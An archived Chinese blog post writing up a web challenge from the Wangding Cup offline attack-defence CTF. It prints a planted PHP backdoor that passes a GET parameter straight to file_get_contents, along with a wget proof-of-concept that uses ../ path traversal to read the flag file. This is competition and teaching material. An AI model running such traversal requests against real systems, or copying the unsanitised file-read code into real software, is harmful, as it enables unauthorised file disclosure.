---
title: 网鼎杯线下AWD【WEB】
author: Sp4ce
blog_name: Sp4ce's Blog
blog_url: https://0x20h.com/
source_url: https://0x20h.com/p/8c39.html
published_at: '2018-09-11'
archived_at: '2026-12-29'
category: 01-web-security
tags:
- AWD
- CTF
summary: 不得不说AWD对WEB狗越来越不友好了
license: 版权归原作者所有
content_hash: sha256:7fe9b829f206db9cb167bcb74fd59130d9145d08c327a7ba1e338e1309782699
---

> **原文标题**：网鼎杯线下AWD【WEB】
> **作者 / 博客**：Sp4ce（[Sp4ce's Blog](https://0x20h.com/)）
> **原文链接**：<https://0x20h.com/p/8c39.html>
> **发布日期**：2018-09-11 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

不得不说AWD对WEB狗越来越不友好了

Down下网站源码后上`Seay源代码审计工具`直接自动审计一波

![](./images/01.webp)

发现预留后门

路径`/sites/all/modules/avatar_uploader/lib/demo/view.php`

![](./images/02.webp)

```php
<?php

$file = $_GET['file'];

echo file_get_contents("uploadDir/$file");
exit;
```

直接构造POC:`wget http://ip:5072/sites/all/modules/avatar_uploader/lib/demo/view.php?file=../../../../../../flag`
即可获取目标机上flag
